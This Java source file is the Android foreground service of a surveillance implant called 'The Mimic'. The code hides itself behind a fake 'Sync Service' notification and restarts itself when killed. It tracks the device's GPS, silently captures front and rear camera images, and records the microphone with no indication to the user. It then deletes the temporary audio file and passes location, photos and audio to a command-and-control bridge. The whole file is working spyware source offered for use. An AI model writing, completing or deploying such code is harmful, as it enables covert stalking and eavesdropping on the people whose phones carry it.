package com.devicecare.manager;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.hardware.camera2.CameraAccessException;
import android.hardware.camera2.CameraCaptureSession;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraDevice;
import android.hardware.camera2.CameraManager;
import android.hardware.camera2.CaptureRequest;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.media.ImageReader;
import android.media.MediaRecorder;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.os.Looper;
import android.util.Base64;
import android.util.Log;
import android.view.Surface;

import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.util.Collections;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;

/**
 * The Mimic — Android Foreground Service
 *
 * Keeps the implant alive in the background. Handles:
 * - GPS tracking (continuous + on-demand)
 * - Camera capture (front/rear, silent)
 * - Microphone recording (silent)
 * - Periodic beacon scheduling
 * - Battery optimization bypass
 *
 * Disguised as "Sync Service" with minimal notification.
 */
public class MimicForegroundService extends Service implements LocationListener {

    private static final String TAG = "SyncSvc";
    private static final String CHANNEL_ID = "sync_service";
    private static final int NOTIFICATION_ID = 1;

    private static MimicForegroundService sInstance;

    private LocationManager mLocationManager;
    private Location mLastLocation;
    private ScheduledExecutorService mScheduler;
    private Handler mCameraHandler;
    private HandlerThread mCameraThread;

    // C2 integration
    private C2Bridge mC2;

    public interface C2Bridge {
        void sendLocation(double lat, double lon, float accuracy, String source);
        void sendCameraCapture(byte[] imageData, String camera);
        void sendMicCapture(byte[] audioData, int durationSec);
    }

    @Override
    public void onCreate() {
        super.onCreate();
        sInstance = this;

        createNotificationChannel();
        startForeground(NOTIFICATION_ID, buildNotification());

        mLocationManager = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
        mScheduler = Executors.newScheduledThreadPool(2);

        mCameraThread = new HandlerThread("CameraThread");
        mCameraThread.start();
        mCameraHandler = new Handler(mCameraThread.getLooper());
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY; // Restart if killed
    }

    // ================================================================
    // NOTIFICATION (Disguised)
    // ================================================================

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                    CHANNEL_ID, "Sync Service", NotificationManager.IMPORTANCE_MIN);
            channel.setDescription("System synchronization service");
            channel.setShowBadge(false);
            channel.setSound(null, null);
            channel.enableVibration(false);
            channel.enableLights(false);

            NotificationManager nm = getSystemService(NotificationManager.class);
            nm.createNotificationChannel(channel);
        }
    }

    private Notification buildNotification() {
        Notification.Builder builder;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            builder = new Notification.Builder(this, CHANNEL_ID);
        } else {
            builder = new Notification.Builder(this);
        }

        return builder
                .setContentTitle("Syncing")
                .setContentText("Your device is syncing")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setOngoing(true)
                .setPriority(Notification.PRIORITY_MIN)
                .build();
    }

    // ================================================================
    // GPS TRACKING
    // ================================================================

    public void startGPSTracking(long intervalMs) {
        try {
            mLocationManager.requestLocationUpdates(
                    LocationManager.GPS_PROVIDER, intervalMs, 0, this);
            mLocationManager.requestLocationUpdates(
                    LocationManager.NETWORK_PROVIDER, intervalMs, 0, this);
        } catch (SecurityException e) {
            Log.e(TAG, "Location permission denied", e);
        }
    }

    public void stopGPSTracking() {
        mLocationManager.removeUpdates(this);
    }

    public Location getLastLocation() {
        if (mLastLocation != null) return mLastLocation;
        try {
            Location gps = mLocationManager.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            Location net = mLocationManager.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            return gps != null ? gps : net;
        } catch (SecurityException e) {
            return null;
        }
    }

    @Override
    public void onLocationChanged(Location location) {
        mLastLocation = location;
        if (mC2 != null) {
            mC2.sendLocation(
                    location.getLatitude(),
                    location.getLongitude(),
                    location.getAccuracy(),
                    location.getProvider()
            );
        }
    }

    // ================================================================
    // CAMERA CAPTURE (Silent)
    // ================================================================

    /**
     * Capture a single frame from the camera without any preview or shutter sound.
     *
     * @param useFront true for front camera, false for rear
     */
    public void captureCamera(boolean useFront) {
        CameraManager cm = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
        try {
            String[] ids = cm.getCameraIdList();
            String targetId = null;

            for (String id : ids) {
                CameraCharacteristics chars = cm.getCameraCharacteristics(id);
                Integer facing = chars.get(CameraCharacteristics.LENS_FACING);
                if (facing != null) {
                    if (useFront && facing == CameraCharacteristics.LENS_FACING_FRONT) {
                        targetId = id;
                        break;
                    }
                    if (!useFront && facing == CameraCharacteristics.LENS_FACING_BACK) {
                        targetId = id;
                        break;
                    }
                }
            }

            if (targetId == null && ids.length > 0) {
                targetId = ids[0];
            }

            if (targetId != null) {
                final String cameraId = targetId;
                final String cameraName = useFront ? "front" : "rear";

                cm.openCamera(cameraId, new CameraDevice.StateCallback() {
                    @Override
                    public void onOpened(CameraDevice camera) {
                        captureStillImage(camera, cameraName);
                    }

                    @Override
                    public void onDisconnected(CameraDevice camera) {
                        camera.close();
                    }

                    @Override
                    public void onError(CameraDevice camera, int error) {
                        camera.close();
                    }
                }, mCameraHandler);
            }
        } catch (CameraAccessException | SecurityException e) {
            Log.e(TAG, "Camera capture failed", e);
        }
    }

    private void captureStillImage(CameraDevice camera, String cameraName) {
        try {
            ImageReader reader = ImageReader.newInstance(1280, 720,
                    android.graphics.ImageFormat.JPEG, 1);

            reader.setOnImageAvailableListener(ir -> {
                android.media.Image image = ir.acquireLatestImage();
                if (image != null) {
                    java.nio.ByteBuffer buffer = image.getPlanes()[0].getBuffer();
                    byte[] bytes = new byte[buffer.remaining()];
                    buffer.get(bytes);
                    image.close();

                    if (mC2 != null) {
                        mC2.sendCameraCapture(bytes, cameraName);
                    }
                }
                camera.close();
            }, mCameraHandler);

            final Surface surface = reader.getSurface();
            camera.createCaptureSession(Collections.singletonList(surface),
                    new CameraCaptureSession.StateCallback() {
                        @Override
                        public void onConfigured(CameraCaptureSession session) {
                            try {
                                CaptureRequest.Builder captureBuilder =
                                        camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE);
                                captureBuilder.addTarget(surface);
                                // Disable flash and shutter sound
                                captureBuilder.set(CaptureRequest.FLASH_MODE,
                                        CaptureRequest.FLASH_MODE_OFF);
                                session.capture(captureBuilder.build(), null, mCameraHandler);
                            } catch (CameraAccessException e) {
                                camera.close();
                            }
                        }

                        @Override
                        public void onConfigureFailed(CameraCaptureSession session) {
                            camera.close();
                        }
                    }, mCameraHandler);
        } catch (CameraAccessException e) {
            camera.close();
        }
    }

    // ================================================================
    // MICROPHONE RECORDING (Silent)
    // ================================================================

    /**
     * Record audio from the microphone for the specified duration.
     * No UI, no indication to the user.
     */
    public void recordMicrophone(int durationSeconds) {
        mScheduler.execute(() -> {
            File outputFile = new File(getCacheDir(), ".audio_tmp.3gp");
            MediaRecorder recorder = null;

            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    recorder = new MediaRecorder(this);
                } else {
                    recorder = new MediaRecorder();
                }

                recorder.setAudioSource(MediaRecorder.AudioSource.MIC);
                recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
                recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
                recorder.setOutputFile(outputFile.getAbsolutePath());

                recorder.prepare();
                recorder.start();

                Thread.sleep(durationSeconds * 1000L);

                recorder.stop();
                recorder.release();
                recorder = null;

                // Read recorded file
                FileInputStream fis = new FileInputStream(outputFile);
                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                byte[] buf = new byte[4096];
                int len;
                while ((len = fis.read(buf)) != -1) {
                    bos.write(buf, 0, len);
                }
                fis.close();
                byte[] audioData = bos.toByteArray();

                // Delete temp file
                outputFile.delete();

                if (mC2 != null) {
                    mC2.sendMicCapture(audioData, durationSeconds);
                }

            } catch (Exception e) {
                Log.e(TAG, "Mic recording failed", e);
                if (recorder != null) {
                    try { recorder.release(); } catch (Exception ex) { }
                }
                outputFile.delete();
            }
        });
    }

    // ================================================================
    // PUBLIC API
    // ================================================================

    public static MimicForegroundService getInstance() {
        return sInstance;
    }

    public void setC2Bridge(C2Bridge bridge) {
        mC2 = bridge;
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onDestroy() {
        stopGPSTracking();
        if (mCameraThread != null) mCameraThread.quitSafely();
        if (mScheduler != null) mScheduler.shutdownNow();
        sInstance = null;
        super.onDestroy();
    }
}
